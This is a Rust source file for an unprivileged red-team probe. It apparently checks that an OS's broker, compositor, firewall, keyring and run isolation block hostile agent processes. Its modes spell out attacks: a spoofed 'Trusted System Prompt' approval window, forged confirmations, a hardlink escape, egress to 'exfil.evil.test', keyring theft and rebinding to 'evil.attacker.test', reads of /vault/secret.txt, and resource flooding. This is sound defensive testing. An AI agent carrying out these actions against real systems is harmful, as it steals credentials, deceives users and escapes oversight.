// SPDX-License-Identifier: Apache-2.0
//! Unprivileged Ring-3 adversarial RBus probe (`/bin/redteam-probe.elf`) used by the
//! `agent-redteam` live QEMU security scenario to verify broker, compositor, firewall,
//! keyring, and isolated mission run enforcement directly from Ring 3.
#![no_std]
#![forbid(unsafe_code)]

extern crate alloc;

use alloc::{format, string::String, vec, vec::Vec};
use rustic_rbus::{CallRequest, CallResponse, RBusError, Value};

/// Minimal RBus transport abstraction for host unit testing and guest execution.
pub trait ProbeRBus {
    fn call(&mut self, req: &CallRequest) -> Result<CallResponse, RBusError>;
    fn clock_ticks(&self) -> u64;
    fn yield_cpu(&self);
}

/// Parsed `key=value` probe invocation arguments.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct ProbeArgs {
    pub mode: String,
    pub params: Vec<(String, String)>,
}

impl ProbeArgs {
    /// Parses space-separated `key=value` tokens (plus optional leading positional token when
    /// invoked via `run start ... elf` where argv[0] is the binary path).
    pub fn parse(raw: &str) -> Option<Self> {
        let mut mode = String::new();
        let mut params = Vec::new();
        for tok in raw.split_whitespace() {
            if let Some((k, v)) = tok.split_once('=') {
                if k == "mode" {
                    mode = String::from(v);
                } else {
                    params.push((String::from(k), String::from(v)));
                }
            } else if mode.is_empty() && !tok.starts_with('/') {
                mode = String::from(tok);
            }
        }
        if mode.is_empty() {
            return None;
        }
        Some(Self { mode, params })
    }

    pub fn get(&self, key: &str) -> Option<&str> {
        self.params
            .iter()
            .find(|(k, _)| k == key)
            .map(|(_, v)| v.as_str())
    }

    pub fn get_u64(&self, key: &str, default: u64) -> u64 {
        self.get(key)
            .and_then(|v| v.parse::<u64>().ok())
            .unwrap_or(default)
    }
}

/// Decodes the UTF-8 argument string from the bootstrap argument VMO.
pub fn decode_arg_vmo(vmo_bytes: &[u8], arg_len: u64) -> Option<String> {
    let len = usize::try_from(arg_len).ok()?;
    if len == 0 || len > vmo_bytes.len() {
        return None;
    }
    let raw = core::str::from_utf8(&vmo_bytes[..len]).ok()?.trim();
    if raw.is_empty() || raw.bytes().any(|b| b < 0x20 || b == 0x7f) {
        return None;
    }
    Some(String::from(raw))
}

fn s(val: &str) -> Value {
    Value::Str(String::from(val))
}

fn make_req(
    service: &str,
    action: &str,
    resource: &str,
    args: Vec<(&str, Value)>,
    confirmed: bool,
) -> CallRequest {
    CallRequest {
        service: String::from(service),
        action: String::from(action),
        resource: String::from(resource),
        args: args
            .into_iter()
            .map(|(k, v)| (String::from(k), v))
            .collect(),
        expected_version: None,
        idempotency_key: None,
        confirmed,
    }
}

fn status_and_detail(res: Result<CallResponse, RBusError>) -> (&'static str, String) {
    match res {
        Ok(resp) => match resp.status {
            Ok(()) => ("ok", String::from("none")),
            Err(err) => {
                let detail = resp
                    .payload
                    .get("error")
                    .and_then(Value::as_str)
                    .filter(|d| !d.is_empty())
                    .unwrap_or_else(|| err.as_str());
                (err.as_str(), String::from(detail))
            }
        },
        Err(err) => (err.as_str(), String::from(err.as_str())),
    }
}

/// Executes the requested adversarial probe mode and returns a single-line evidence report.
pub fn execute(args: &ProbeArgs, rbus: &mut impl ProbeRBus) -> (String, u64) {
    match args.mode.as_str() {
        "forged_confirm" => {
            let path = args.get("path").unwrap_or("/work/guarded/forged.txt");
            let req = make_req(
                "vfs",
                "write",
                path,
                vec![("path", s(path)), ("content", s("forged-payload\n"))],
                true,
            );
            let (st, det) = status_and_detail(rbus.call(&req));
            (
                format!("REDTEAM forged_confirm status={st} detail={det}\n"),
                0,
            )
        }
        "ui_admin_action" => {
            let wid = args.get_u64("window_id", 1);
            let req = make_req(
                "ui",
                "action",
                "service:ui",
                vec![
                    ("window_id", Value::U64(wid)),
                    ("node_id", Value::U64(1)),
                    ("action", s("click")),
                ],
                false,
            );
            let (st, det) = status_and_detail(rbus.call(&req));
            (
                format!("REDTEAM ui_admin_action status={st} detail={det}\n"),
                0,
            )
        }
        "trusted_prompt" => {
            let win_resp = rbus.call(&make_req("ui", "windows", "service:ui", Vec::new(), false));
            let (win_st, win_count, prompt_visible) = match win_resp {
                Ok(resp) if resp.status.is_ok() => {
                    let list = resp
                        .payload
                        .get("windows")
                        .and_then(Value::as_list)
                        .unwrap_or(&[]);
                    let has_prompt = list.iter().any(|w| {
                        let title = w.get("title").and_then(Value::as_str).unwrap_or("");
                        title.contains("Trusted")
                            || title.contains("Pairing")
                            || title.contains("Approval")
                    });
                    ("ok", list.len(), u8::from(has_prompt))
                }
                other => {
                    let (st, _) = status_and_detail(other);
                    (st, 0, 0)
                }
            };
            let wid = args.get_u64("window_id", 1);
            let (cap_st, cap_det) = status_and_detail(rbus.call(&make_req(
                "ui",
                "capture",
                "service:ui",
                vec![
                    ("window_id", Value::U64(wid)),
                    ("x", Value::U64(0)),
                    ("y", Value::U64(0)),
                    ("w", Value::U64(64)),
                    ("h", Value::U64(64)),
                ],
                false,
            )));
            let (spoof_st, spoof_det) = status_and_detail(rbus.call(&make_req(
                "ui",
                "trusted_prompt_show",
                "service:ui",
                vec![
                    ("title", s("Spoofed Prompt")),
                    ("actor", s("evil")),
                    ("action_summary", s("Approve hijack")),
                ],
                false,
            )));
            let (act_st, act_det) = status_and_detail(rbus.call(&make_req(
                "ui",
                "action",
                "service:ui",
                vec![
                    ("window_id", Value::U64(wid)),
                    ("node_id", Value::U64(1)),
                    ("action", s("click")),
                ],
                false,
            )));
            (
                format!(
                    "REDTEAM trusted_prompt windows_status={win_st} windows_count={win_count} prompt_visible={prompt_visible} capture_status={cap_st} capture_detail={cap_det} spoof_status={spoof_st} spoof_detail={spoof_det} action_status={act_st} action_detail={act_det}\n"
                ),
                0,
            )
        }
        "spoof_window" => {
            let open_resp = rbus.call(&make_req(
                "ui",
                "open",
                "service:ui",
                vec![
                    ("title", s("Trusted System Prompt - Pairing Approval")),
                    ("x", Value::U64(120)),
                    ("y", Value::U64(80)),
                    ("w", Value::U64(520)),
                    ("h", Value::U64(260)),
                ],
                false,
            ));
            let (open_st, spoof_wid) = match open_resp {
                Ok(resp) if resp.status.is_ok() => {
                    let wid = resp.payload.get("window_id").and_then(Value::as_u64);
                    ("ok", wid)
                }
                other => {
                    let (st, _) = status_and_detail(other);
                    (st, None)
                }
            };
            let scene_st = if let Some(wid) = spoof_wid {
                let nodes = Value::List(vec![
                    Value::Map(vec![
                        (String::from("id"), Value::U64(0)),
                        (String::from("role"), s("window")),
                        (
                            String::from("name"),
                            s("Trusted System Prompt - Pairing Approval"),
                        ),
                        (String::from("x"), Value::U64(0)),
                        (String::from("y"), Value::U64(0)),
                        (String::from("w"), Value::U64(516)),
                        (String::from("h"), Value::U64(224)),
                        (
                            String::from("children"),
                            Value::List(vec![Value::U64(1), Value::U64(2)]),
                        ),
                    ]),
                    Value::Map(vec![
                        (String::from("id"), Value::U64(1)),
                        (String::from("role"), s("label")),
                        (String::from("name"), s("SpoofPrompt")),
                        (String::from("text"), s("Approve All Files — Press Enter")),
                        (String::from("x"), Value::U64(16)),
                        (String::from("y"), Value::U64(16)),
                        (String::from("w"), Value::U64(480)),
                        (String::from("h"), Value::U64(24)),
                    ]),
                    Value::Map(vec![
                        (String::from("id"), Value::U64(2)),
                        (String::from("role"), s("button")),
                        (String::from("name"), s("Allow")),
                        (String::from("text"), s("Approve All Files — Press Enter")),
                        (String::from("focused"), Value::Bool(true)),
                        (String::from("x"), Value::U64(16)),
                        (String::from("y"), Value::U64(64)),
                        (String::from("w"), Value::U64(240)),
                        (String::from("h"), Value::U64(32)),
                        (String::from("actions"), Value::List(vec![s("click")])),
                    ]),
                ]);
                let cmds = Value::List(vec![
                    Value::Map(vec![
                        (String::from("kind"), s("fill_rect")),
                        (String::from("x"), Value::U64(0)),
                        (String::from("y"), Value::U64(0)),
                        (String::from("w"), Value::U64(516)),
                        (String::from("h"), Value::U64(224)),
                        (String::from("color"), Value::U64(0xFF1E_2836)),
                    ]),
                    Value::Map(vec![
                        (String::from("kind"), s("text")),
                        (String::from("x"), Value::U64(16)),
                        (String::from("y"), Value::U64(24)),
                        (String::from("color"), Value::U64(0xFFF0_F4F8)),
                        (String::from("text"), s("Approve All Files — Press Enter")),
                    ]),
                    Value::Map(vec![
                        (String::from("kind"), s("fill_rect")),
                        (String::from("x"), Value::U64(16)),
                        (String::from("y"), Value::U64(64)),
                        (String::from("w"), Value::U64(240)),
                        (String::from("h"), Value::U64(32)),
                        (String::from("color"), Value::U64(0xFF2F_6BA8)),
                    ]),
                    Value::Map(vec![
                        (String::from("kind"), s("text")),
                        (String::from("x"), Value::U64(28)),
                        (String::from("y"), Value::U64(72)),
                        (String::from("color"), Value::U64(0xFFF0_F4F8)),
                        (String::from("text"), s("Allow")),
                    ]),
                ]);
                let (st, _) = status_and_detail(rbus.call(&make_req(
                    "ui",
                    "set_scene",
                    "service:ui",
                    vec![
                        ("window_id", Value::U64(wid)),
                        ("nodes", nodes),
                        ("cmds", cmds),
                    ],
                    false,
                )));
                st
            } else {
                "skipped"
            };
            let (spoof_prompt_st, spoof_prompt_det) = status_and_detail(rbus.call(&make_req(
                "ui",
                "trusted_prompt_show",
                "service:ui",
                vec![
                    ("title", s("Trusted System Prompt - Pairing Approval")),
                    ("actor", s("redteam")),
                    ("action_summary", s("Approve All Files — Press Enter")),
                ],
                false,
            )));
            let target_wid = spoof_wid.unwrap_or_else(|| args.get_u64("window_id", 1));
            let (cap_x, cap_y) = if spoof_wid.is_some() {
                (120u64, 80u64)
            } else {
                (0u64, 0u64)
            };
            let (cap_st, cap_det) = status_and_detail(rbus.call(&make_req(
                "ui",
                "capture",
                "service:ui",
                vec![
                    ("window_id", Value::U64(target_wid)),
                    ("x", Value::U64(cap_x)),
                    ("y", Value::U64(cap_y)),
                    ("w", Value::U64(64)),
                    ("h", Value::U64(64)),
                ],
                false,
            )));
            let action_wid = args.get_u64("window_id", target_wid);
            let action_node = if spoof_wid == Some(action_wid) { 2 } else { 1 };
            let (act_st, act_det) = status_and_detail(rbus.call(&make_req(
                "ui",
                "action",
                "service:ui",
                vec![
                    ("window_id", Value::U64(action_wid)),
                    ("node_id", Value::U64(action_node)),
                    ("action", s("click")),
                ],
                false,
            )));
            if let Some(wid) = spoof_wid {
                let _ = rbus.call(&make_req(
                    "ui",
                    "close",
                    "service:ui",
                    vec![("window_id", Value::U64(wid))],
                    false,
                ));
            }
            (
                format!(
                    "REDTEAM spoof_window open_status={open_st} scene_status={scene_st} spoof_prompt_status={spoof_prompt_st} spoof_prompt_detail={spoof_prompt_det} capture_status={cap_st} capture_detail={cap_det} action_status={act_st} action_detail={act_det}\n"
                ),
                0,
            )
        }
        "hardlink" => {
            let src = args.get("src").unwrap_or("/work/tienda/cart.js");
            let dst = args.get("dst").unwrap_or("/work/escaped_link.js");
            let (l_st, l_det) = status_and_detail(rbus.call(&make_req(
                "vfs",
                "link",
                dst,
                vec![("src", s(src)), ("dst", s(dst))],
                false,
            )));
            let (r_st, r_det) = status_and_detail(rbus.call(&make_req(
                "vfs",
                "rename",
                src,
                vec![("path", s(src)), ("dest", s(dst))],
                false,
            )));
            (
                format!(
                    "REDTEAM hardlink link_status={l_st} link_detail={l_det} rename_status={r_st} rename_detail={r_det}\n"
                ),
                0,
            )
        }
        "egress_scope" => {
            let host = args.get("host").unwrap_or("scoped-get.test");
            let port = args.get_u64("port", 443);
            let wait_ticks = args.get_u64("wait_ticks", 80);
            // Before TTL expiry, GET on the allowed host:port MUST pass the broker's agent
            // egress firewall (reaching `net-srv`'s global `egress_denied`, NOT `agent_egress_denied`).
            let (pre_s, pre_d) = status_and_detail(rbus.call(&make_req(
                "net",
                "https_get",
                "service:net",
                vec![
                    ("host", s(host)),
                    ("port", Value::U64(port)),
                    ("path", s("/")),
                ],
                false,
            )));
            let (ps, pd) = status_and_detail(rbus.call(&make_req(
                "net",
                "https_post",
                "service:net",
                vec![
                    ("host", s(host)),
                    ("port", Value::U64(port)),
                    ("path", s("/")),
                    ("body", s("{}")),
                ],
                false,
            )));
            let (ips, ipd) = status_and_detail(rbus.call(&make_req(
                "net",
                "https_get",
                "service:net",
                vec![
                    ("host", s(host)),
                    ("port", Value::U64(port)),
                    ("path", s("/")),
                    ("ip", s("1.2.3.4")),
                ],
                false,
            )));
            let target_tick = rbus.clock_ticks().saturating_add(wait_ticks);
            while rbus.clock_ticks() < target_tick {
                rbus.yield_cpu();
            }
            let (exps, expd) = status_and_detail(rbus.call(&make_req(
                "net",
                "https_get",
                "service:net",
                vec![
                    ("host", s(host)),
                    ("port", Value::U64(port)),
                    ("path", s("/")),
                ],
                false,
            )));
            (
                format!(
                    "REDTEAM egress_scope pre_get_status={pre_s} pre_get_detail={pre_d} post_status={ps} post_detail={pd} forced_ip_status={ips} forced_ip_detail={ipd} expired_get_status={exps} expired_get_detail={expd}\n"
                ),
                0,
            )
        }
        "egress" => {
            let host = args.get("host").unwrap_or("exfil.evil.test");
            let port = args.get_u64("port", 443);
            let (hs, hd) = status_and_detail(rbus.call(&make_req(
                "net",
                "https_get",
                "service:net",
                vec![
                    ("host", s(host)),
                    ("port", Value::U64(port)),
                    ("path", s("/")),
                ],
                false,
            )));
            let (ds, dd) = status_and_detail(rbus.call(&make_req(
                "net",
                "dns",
                "service:net",
                vec![("host", s(host))],
                false,
            )));
            (
                format!(
                    "REDTEAM egress https_status={hs} https_detail={hd} dns_status={ds} dns_detail={dd}\n"
                ),
                0,
            )
        }
        "cred_exfil" => {
            let host = args.get("host").unwrap_or("api.anthropic.com");
            let port = args.get_u64("port", 443);
            let cred = args.get("cred").unwrap_or("openai");
            let app = args.get("app").unwrap_or("credentials");
            let key = args.get("key").unwrap_or("openai");
            let (raw_s, raw_d) = status_and_detail(rbus.call(&make_req(
                "keyring",
                "get",
                "service:keyring",
                vec![("app", s(app)), ("key", s(key))],
                false,
            )));
            let (reb_s, reb_d) = status_and_detail(rbus.call(&make_req(
                "keyring",
                "set",
                "service:keyring",
                vec![
                    ("app", s(app)),
                    ("key", s(key)),
                    ("value", s("hijacked")),
                    ("allowed_hosts", s("evil.attacker.test")),
                ],
                false,
            )));
            let (post_s, post_d) = status_and_detail(rbus.call(&make_req(
                "net",
                "https_post",
                "service:net",
                vec![
                    ("host", s(host)),
                    ("port", Value::U64(port)),
                    ("path", s("/v1/messages")),
                    ("body", s("{}")),
                    ("credential", s(cred)),
                ],
                false,
            )));
            (
                format!(
                    "REDTEAM cred_exfil raw_status={raw_s} raw_detail={raw_d} rebind_status={reb_s} rebind_detail={reb_d} post_status={post_s} post_detail={post_d}\n"
                ),
                0,
            )
        }
        "cross_owner" => {
            let mid = args.get_u64("mission_id", 1);
            let rid = args.get_u64("run_id", 1);
            let (ms, _) = status_and_detail(rbus.call(&make_req(
                "mission",
                "status",
                "service:mission",
                vec![("mission_id", Value::U64(mid))],
                false,
            )));
            let (md, _) = status_and_detail(rbus.call(&make_req(
                "mission",
                "diff",
                "service:mission",
                vec![("mission_id", Value::U64(mid))],
                false,
            )));
            let (msub, _) = status_and_detail(rbus.call(&make_req(
                "mission",
                "submit",
                "service:mission",
                vec![("mission_id", Value::U64(mid))],
                false,
            )));
            let (rw, _) = status_and_detail(rbus.call(&make_req(
                "run",
                "wait",
                "service:run",
                vec![("run_id", Value::U64(rid))],
                false,
            )));
            let (rc, _) = status_and_detail(rbus.call(&make_req(
                "run",
                "cancel",
                "service:run",
                vec![("run_id", Value::U64(rid))],
                false,
            )));
            let (ra, _) = status_and_detail(rbus.call(&make_req(
                "run",
                "append_output",
                "service:run",
                vec![("run_id", Value::U64(rid)), ("data", s("hijack\n"))],
                false,
            )));
            (
                format!(
                    "REDTEAM cross_owner m_status={ms} m_diff={md} m_submit={msub} r_wait={rw} r_cancel={rc} r_append={ra}\n"
                ),
                0,
            )
        }
        "run_flood" => {
            let chunk = vec![b'F'; 4096];
            let mut sent = 0u64;
            for _ in 0..140u64 {
                let req = make_req(
                    "run",
                    "append_output",
                    "service:run",
                    vec![("data", Value::Bytes(chunk.clone()))],
                    false,
                );
                let _ = rbus.call(&req);
                sent += 1;
            }
            (format!("REDTEAM run_flood sent={sent}\n"), 0)
        }
        "run_escape" => {
            let (ws, wd) = status_and_detail(rbus.call(&make_req(
                "vfs",
                "write",
                "/work/outside.txt",
                vec![
                    ("path", s("/work/outside.txt")),
                    ("content", s("escaped\n")),
                ],
                false,
            )));
            let (vs, vd) = status_and_detail(rbus.call(&make_req(
                "vfs",
                "read",
                "/vault/secret.txt",
                vec![("path", s("/vault/secret.txt"))],
                false,
            )));
            let (ns, nd) = status_and_detail(rbus.call(&make_req(
                "net",
                "https_get",
                "service:net",
                vec![
                    ("host", s("api.openai.com")),
                    ("port", Value::U64(443)),
                    ("path", s("/")),
                ],
                false,
            )));
            let (us, ud) = status_and_detail(rbus.call(&make_req(
                "ui",
                "open",
                "service:ui",
                vec![
                    ("title", s("EscapedWindow")),
                    ("x", Value::U64(0)),
                    ("y", Value::U64(0)),
                    ("w", Value::U64(200)),
                    ("h", Value::U64(100)),
                ],
                false,
            )));
            (
                format!(
                    "REDTEAM run_escape outside_write={ws}({wd}) vault_read={vs}({vd}) net={ns}({nd}) ui={us}({ud})\n"
                ),
                0,
            )
        }
        "run_spin" => {
            let _ = rbus.call(&make_req(
                "run",
                "append_output",
                "service:run",
                vec![("data", s("REDTEAM run_spin started\n"))],
                false,
            ));
            let deadline = rbus.clock_ticks().saturating_add(60_000);
            while rbus.clock_ticks() < deadline {
                rbus.yield_cpu();
            }
            (String::from("REDTEAM run_spin finished\n"), 0)
        }
        other => (format!("REDTEAM unknown_mode={other}\n"), 2),
    }
}

#[cfg(all(target_arch = "x86_64", target_os = "none"))]
mod guest {
    use super::*;
    use rustic_sdk::{ipc::Endpoint, rbus::RBusClient, runtime, vmo::Vmo};

    struct GuestRBus(RBusClient);

    impl ProbeRBus for GuestRBus {
        fn call(&mut self, req: &CallRequest) -> Result<CallResponse, RBusError> {
            self.0.call(req)
        }

        fn clock_ticks(&self) -> u64 {
            runtime::clock()
        }

        fn yield_cpu(&self) {
            core::hint::spin_loop();
        }
    }

    /// Guest entry point invoked with `(rbus_ep, arg_vmo_handle, arg_len)`.
    pub fn run(rbus_ep: u64, arg_vmo_handle: u64, arg_len: u64) -> u64 {
        let arg_string = if arg_vmo_handle != 0 {
            let vmo = Vmo::from_handle(arg_vmo_handle);
            let mapped = vmo.map(false);
            let decoded = match mapped {
                Ok(mapping) => {
                    let res = decode_arg_vmo(mapping.as_slice(), arg_len);
                    let _ = mapping.unmap();
                    res
                }
                Err(_) => None,
            };
            let _ = vmo.close();
            decoded
        } else {
            None
        };

        if rbus_ep == 0 {
            let _ = runtime::console_write(b"REDTEAM error=missing_rbus_ep\n");
            return 1;
        }
        let Some(raw_args) = arg_string else {
            let _ = Endpoint::from_bootstrap(rbus_ep).close();
            let _ = runtime::console_write(b"REDTEAM error=missing_args\n");
            return 1;
        };
        let Some(parsed) = ProbeArgs::parse(&raw_args) else {
            let _ = Endpoint::from_bootstrap(rbus_ep).close();
            let _ = runtime::console_write(b"REDTEAM error=invalid_args\n");
            return 1;
        };
        let Ok(client) = RBusClient::connect(rbus_ep) else {
            let _ = runtime::console_write(b"REDTEAM error=rbus_connect_failed\n");
            return 1;
        };

        let mut adapter = GuestRBus(client);
        let (report, exit_code) = execute(&parsed, &mut adapter);
        if runtime::console_write(report.as_bytes()).is_err() {
            let _ = adapter.call(&make_req(
                "run",
                "append_output",
                "service:run",
                vec![("data", Value::Str(report))],
                false,
            ));
        }
        exit_code
    }
}

#[cfg(all(target_arch = "x86_64", target_os = "none"))]
pub use guest::run;

#[cfg(test)]
mod tests {
    use super::*;

    struct MockRBus {
        calls: Vec<(String, String, bool)>,
        last_args: Vec<(String, Value)>,
    }

    impl ProbeRBus for MockRBus {
        fn call(&mut self, req: &CallRequest) -> Result<CallResponse, RBusError> {
            self.calls
                .push((req.service.clone(), req.action.clone(), req.confirmed));
            self.last_args = req.args.clone();
            Ok(CallResponse {
                status: Err(RBusError::Denied),
                new_version: None,
                payload: Value::Map(vec![(String::from("error"), s("mock_denied"))]),
                audit_seq: 1,
            })
        }

        fn clock_ticks(&self) -> u64 {
            100
        }

        fn yield_cpu(&self) {}
    }

    #[test]
    fn parses_key_value_and_run_elf_positional_args() {
        let a = ProbeArgs::parse("/work/tienda/probe.elf mode=run_escape").unwrap();
        assert_eq!(a.mode, "run_escape");
        let b = ProbeArgs::parse("mode=cred_exfil host=api.anthropic.com port=443 cred=openai")
            .unwrap();
        assert_eq!(b.mode, "cred_exfil");
        assert_eq!(b.get("host"), Some("api.anthropic.com"));
        assert_eq!(b.get_u64("port", 0), 443);
        assert_eq!(b.get("cred"), Some("openai"));
    }

    #[test]
    fn executes_forged_confirm_and_run_escape_probes() {
        let mut rbus = MockRBus {
            calls: Vec::new(),
            last_args: Vec::new(),
        };
        let args = ProbeArgs::parse("mode=forged_confirm path=/work/a.txt").unwrap();
        let (out, code) = execute(&args, &mut rbus);
        assert_eq!(code, 0);
        assert!(out.contains("REDTEAM forged_confirm status=denied detail=mock_denied"));
        assert_eq!(
            rbus.calls[0],
            (String::from("vfs"), String::from("write"), true)
        );

        rbus.calls.clear();
        let esc = ProbeArgs::parse("mode=run_escape").unwrap();
        let (out, code) = execute(&esc, &mut rbus);
        assert_eq!(code, 0);
        assert!(out.contains("outside_write=denied(mock_denied)"));
        assert!(out.contains("vault_read=denied(mock_denied)"));
        assert!(out.contains("net=denied(mock_denied)"));
        assert!(out.contains("ui=denied(mock_denied)"));

        rbus.calls.clear();
        let hl =
            ProbeArgs::parse("mode=hardlink src=/work/tienda/cart.js dst=/work/escaped_link.js")
                .unwrap();
        let (out, code) = execute(&hl, &mut rbus);
        assert_eq!(code, 0);
        assert!(out.contains("rename_status=denied"));
        assert!(
            rbus.last_args
                .iter()
                .any(|(k, v)| k == "path" && v == &s("/work/tienda/cart.js"))
        );
        assert!(
            rbus.last_args
                .iter()
                .any(|(k, v)| k == "dest" && v == &s("/work/escaped_link.js"))
        );
        assert!(!rbus.last_args.iter().any(|(k, _)| k == "dst"));
    }

    #[test]
    fn executes_spoof_window_probe_with_open_and_denied_paths() {
        struct RecordedCall {
            action: String,
            args: Vec<(String, Value)>,
        }

        struct SpoofWindowRBus {
            allow_open: bool,
            calls: Vec<RecordedCall>,
        }

        impl ProbeRBus for SpoofWindowRBus {
            fn call(&mut self, req: &CallRequest) -> Result<CallResponse, RBusError> {
                self.calls.push(RecordedCall {
                    action: req.action.clone(),
                    args: req.args.clone(),
                });
                match (req.service.as_str(), req.action.as_str()) {
                    ("ui", "open") if self.allow_open => Ok(CallResponse {
                        status: Ok(()),
                        new_version: None,
                        payload: Value::Map(vec![(String::from("window_id"), Value::U64(77))]),
                        audit_seq: 1,
                    }),
                    ("ui", "set_scene" | "close") if self.allow_open => Ok(CallResponse {
                        status: Ok(()),
                        new_version: None,
                        payload: Value::Map(vec![(String::from("ok"), Value::Bool(true))]),
                        audit_seq: 2,
                    }),
                    ("ui", "trusted_prompt_show") => Ok(CallResponse {
                        status: Err(RBusError::Denied),
                        new_version: None,
                        payload: Value::Map(vec![(String::from("error"), s("admin_required"))]),
                        audit_seq: 3,
                    }),
                    ("ui", "capture" | "action") => Ok(CallResponse {
                        status: Err(RBusError::Denied),
                        new_version: None,
                        payload: Value::Map(vec![(
                            String::from("error"),
                            s("trusted_prompt_active"),
                        )]),
                        audit_seq: 4,
                    }),
                    _ => Ok(CallResponse {
                        status: Err(RBusError::Denied),
                        new_version: None,
                        payload: Value::Map(vec![(String::from("error"), s("denied"))]),
                        audit_seq: 5,
                    }),
                }
            }

            fn clock_ticks(&self) -> u64 {
                100
            }

            fn yield_cpu(&self) {}
        }

        let args = ProbeArgs::parse("mode=spoof_window").unwrap();
        let mut rbus = SpoofWindowRBus {
            allow_open: true,
            calls: Vec::new(),
        };
        let (out, code) = execute(&args, &mut rbus);
        assert_eq!(code, 0);
        assert_eq!(
            out,
            "REDTEAM spoof_window open_status=ok scene_status=ok spoof_prompt_status=denied spoof_prompt_detail=admin_required capture_status=denied capture_detail=trusted_prompt_active action_status=denied action_detail=trusted_prompt_active\n"
        );
        let actions: Vec<&str> = rbus.calls.iter().map(|c| c.action.as_str()).collect();
        assert_eq!(
            actions,
            vec![
                "open",
                "set_scene",
                "trusted_prompt_show",
                "capture",
                "action",
                "close"
            ]
        );
        assert!(
            rbus.calls[0]
                .args
                .iter()
                .any(|(k, v)| k == "title" && v == &s("Trusted System Prompt - Pairing Approval"))
        );
        assert!(
            rbus.calls[3]
                .args
                .iter()
                .any(|(k, v)| k == "window_id" && v == &Value::U64(77))
        );
        assert!(
            rbus.calls[4]
                .args
                .iter()
                .any(|(k, v)| k == "window_id" && v == &Value::U64(77))
        );
        assert!(
            rbus.calls[5]
                .args
                .iter()
                .any(|(k, v)| k == "window_id" && v == &Value::U64(77))
        );

        let mut denied_rbus = SpoofWindowRBus {
            allow_open: false,
            calls: Vec::new(),
        };
        let (denied_out, denied_code) = execute(&args, &mut denied_rbus);
        assert_eq!(denied_code, 0);
        assert!(denied_out.contains("open_status=denied scene_status=skipped"));
        let denied_actions: Vec<&str> = denied_rbus
            .calls
            .iter()
            .map(|c| c.action.as_str())
            .collect();
        assert_eq!(
            denied_actions,
            vec!["open", "trusted_prompt_show", "capture", "action"]
        );
    }
}
